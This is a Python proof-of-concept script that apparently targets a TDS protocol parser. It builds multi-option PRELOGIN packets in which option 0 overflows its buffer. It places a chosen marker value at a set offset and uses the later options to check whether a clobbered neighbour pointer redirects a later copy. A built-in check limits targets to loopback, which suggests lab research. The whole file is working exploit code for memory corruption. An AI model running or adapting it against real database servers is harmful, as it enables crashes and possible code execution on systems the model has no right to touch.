#!/usr/bin/env python3
"""Loopback-only multi-option TDS PRELOGIN sender for W3.

Each option is token(1)+offset(2)+length(2); the parser copies `length` bytes
per option from the wire, in option order, into that option's StringInfo.
Option 0 carries the overflow; later options let us observe whether a
clobbered neighbour pointer changes a subsequent copy destination.
"""
import argparse
import binascii
import socket
import struct
import sys

TDS_PRELOGIN = 0x12
MAX_PAYLOAD = 4096 - 8


def build(lengths, opt0_marker_offset, opt0_marker_hex, later_hex):
    payloads = []
    p0 = bytearray((i * 0x11 + 0x20) & 0xFF for i in range(lengths[0]))
    marker = binascii.unhexlify(opt0_marker_hex)
    if opt0_marker_offset + len(marker) > lengths[0]:
        raise ValueError("marker does not fit option 0")
    p0[opt0_marker_offset:opt0_marker_offset + len(marker)] = marker
    payloads.append(bytes(p0))
    for i, length in enumerate(lengths[1:]):
        fill = binascii.unhexlify(later_hex) if later_hex else bytes([0x41])
        p = (fill * (length // len(fill) + 1))[:length]
        payloads.append(p)
    table = b"".join(bytes([i]) + struct.pack(">HH", 0, n)
                     for i, n in enumerate(lengths)) + b"\xff"
    return table + b"".join(payloads)


def split(message):
    out = []
    pos = 0
    parts = []
    while pos < len(message):
        parts.append(message[pos:pos + MAX_PAYLOAD])
        pos += MAX_PAYLOAD
    for i, part in enumerate(parts):
        status = 0x01 if i == len(parts) - 1 else 0x00
        out.append(struct.pack(">BBHBB", TDS_PRELOGIN, status,
                                len(part) + 8, 0, 0) + b"\x00\x00" + part)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--lengths", required=True, help="comma-separated option lengths")
    ap.add_argument("--marker-offset", type=int, default=1064)
    ap.add_argument("--marker-hex", default="deadbeefcafebabe")
    ap.add_argument("--later-hex", default="")
    args = ap.parse_args()
    if args.host != "127.0.0.1":
        ap.error("only loopback targets are allowed")
    lengths = [int(x) for x in args.lengths.split(",")]
    if not lengths or lengths[0] < 1:
        ap.error("option 0 length must be positive")
    message = build(lengths, args.marker_offset, args.marker_hex, args.later_hex)
    packets = split(message)
    print(f"option_lengths={lengths} message_bytes={len(message)} packets={len(packets)} "
          f"packet_lengths={[len(p) for p in packets]}", flush=True)
    print(f"marker={args.marker_hex} at option0 payload offset {args.marker_offset}",
          flush=True)
    with socket.create_connection((args.host, args.port), timeout=8) as s:
        s.settimeout(8)
        for i, packet in enumerate(packets):
            s.sendall(packet)
            print(f"sent packet {i + 1}: {len(packet)} bytes", flush=True)
        try:
            reply = s.recv(4096)
            print(f"reply_bytes={len(reply)} reply_head={binascii.hexlify(reply[:48]).decode()}",
                  flush=True)
        except socket.timeout:
            print("reply=TIMEOUT", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
